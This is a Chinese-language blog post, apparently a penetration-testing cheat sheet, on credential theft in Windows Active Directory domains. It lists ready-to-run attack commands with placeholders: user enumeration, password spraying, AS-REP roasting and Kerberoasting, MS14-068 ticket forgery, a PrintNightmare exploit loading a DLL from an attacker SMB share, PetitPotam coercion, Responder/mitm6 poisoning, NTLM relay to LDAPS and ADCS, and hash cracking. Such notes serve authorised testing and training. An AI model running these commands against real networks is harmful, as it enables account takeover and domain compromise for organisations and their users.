---
title: "域渗透 03：凭据获取与密码攻击"
date: 2025-02-10
tags: [域渗透, 内网]
summary: "围绕用户名枚举与凭据获取展开，介绍密码喷洒、ASREP/Kerberoasting、MS14-068、PrintNightmare、relay/poisoning 攻击以及常见哈希破解方式。"
cover: assets/covers/8.webp
draft: false
---

## 查找用户名

```
enum4linux -U <dc-ip> | grep 'user:'

crackmapexec smb <ip> -u <user> -p '<password>' --users

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='<domain>',userdb=<users_list_file>" <ip>

OSINT - 在互联网上寻找用户名
```

### 得到账号，但是没有密码

#### 密码喷洒

```
获取域密码策略 ：
crackmapexec <IP> -u 'user' -p 'password' --pass-pol
enum4linx -u 'username' -p 'password' -P <IP>

cme smb <dc-ip> -u user.txt -p password.txt --no-bruteforce # 不爆破，只测试单一的 user=password

cme smb <dc-ip> -u user.txt -p password.txt # 交叉爆破，根据密码策略，失败过多可能会被封禁
```

#### ASREP-Roasting攻击

##### 获取hash

```
python GetNPUsers.py <domain>/ -usersfile <usernames.txt> -format hashcat -outputfile <hashes.domain.txt>

Rubeus asreproast /format:hashcat
```

##### 获取ASREP-Roastable账号

```
Get-DomainUser -PreauthNotRequired -Properties SamAccountName

MATCH (u:User {dontreqpreauth:true}), (c:Computer), p=shortestPath((u)-[*1..]->(c)) RETURN p
```

### 拿到任意一个域用户的账号密码

#### 获取其他账户密码

##### 1.获取域内所有账户名

```
GetADUsers.py -all -dc-ip <dc_ip> <domain>/<username>
```

##### 2.枚举 SMB 共享

```
cme smb <ip> -u <user> -p <password> --shares
```

##### 3.bloodhound

```
bloodhound-python -d <domain> -u <user> -p <password> -gc <dc> -c all
```

##### 4.powerview / pywerview

#### Kerberoasting攻击

##### 获取hash

```
GetUserSPNs.py -request -dc-ip <dc_ip> <domain>/<user>:<password>

Rubeus kerberoast
```

##### 查找 kerberoastable 账号

```
Get-DomainUser -SPN -Properties SamAccountName, ServicePrincipalName

MATCH (u:User {hasspn:true}) RETURN u

MATCH (u:User {hasspn:true}), (c:Computer), p=shortestPath((u)-[*1..]->(c)) RETURN p
```

#### MS14-068

FindSMB2UPTime.py <ip>

```
rpcclient $> lookupnames <name>

wmic useraccount get name,sid

auxiliary/admin/kerberos/ms14_068_kerberos_checksum
```

```
goldenPac.py -dc-ip <dc_ip> <domain>/<user>:'<password>'@<target>
```

```
kerberos::ptc "<ticket>"
```

#### PrintNightmare

```
CVE-2021-1675.py <domain>/<user>:<password>@<target> '\\<smb_server_ip>\<share>\inject.dll'
```

#### 枚举 DNS 服务器

```
dnstool.py -u 'DOMAIN\user' -p 'password' --record '*' --action query <dc_ip>
```

## relay/poisoning攻击

### 扫描没开启SMB签名的机器

```
nmap -Pn -sS -T4 --open --script smb-security-mode -p445 ADDRESS/MASK

use exploit/windows/smb/smb_relay

cme smb $hosts --gen-relay-list relay.txt
```

### PetitPotam

```
PetitPotam.py  -d <domain> <listener_ip> <target_ip>
```

后续可以跟着adcs攻击

### 监听

```
responder -i eth0
mitm6 -d <domain>
```

### 无SMB签名 || 开启IPv6 || ADCS

#### MS08-068

```
use exploit/windows/smb/smb_relay 	#常用于windows2003 / windows server2008
```

```
responder -I eth0 # 记得先关闭本机的 smb 和 http 服务

ntlmrelayx.py -tf targets.txt
```

#### mitm6 -i eth0 -d <domain>

```
ntlmrelayx.py -6 -wh <attacker_ip> -l /tmp -socks -debug

ntlmrelayx.py -6 -wh <attacker_ip> -t smb://<target> -l /tmp -socks -debug

ntlmrelayx.py -t ldaps://<dc_ip> -wh <attacker_ip> --delegate-access

getST.py -spn cifs/<target> <domain>/<netbios_name>\$ -impersonate <user>
```

#### adcs

```
ntlmrelayx.py -t http://<dc_ip>/certsrv/certfnsh.asp -debug -smb2support --adcs --template DomainController

Rubeus.exe asktgt /user:<user> /certificate:<base64-certificate> /ptt
```

### 拿到hash破解

#### LM

```
john --format=lm hash.txt

hashcat -m 3000 -a 3 hash.txt
```

#### NTLM

```
john --format=nt hash.txt

hashcat -m 1000 -a 3 hash.txt
```

#### NTLMv1

```
john --format=netntlm hash.txt

hashcat -m 5500 -a 3 hash.txt
```

#### NTLMv2

```
john --format=netntlmv2 hash.txt

hashcat -m 5600 -a 0 hash.txt rockyou.txt
```

#### Kerberos 5 TGS

```
john spn.txt --format=krb5tgs --wordlist=rockyou.txt

hashcat -m 13100 -a 0 spn.txt rockyou.txt
```

#### Kerberos ASREP

```
hashcat -m 18200 -a 0 AS-REP_roast-hashes rockyou.txt
```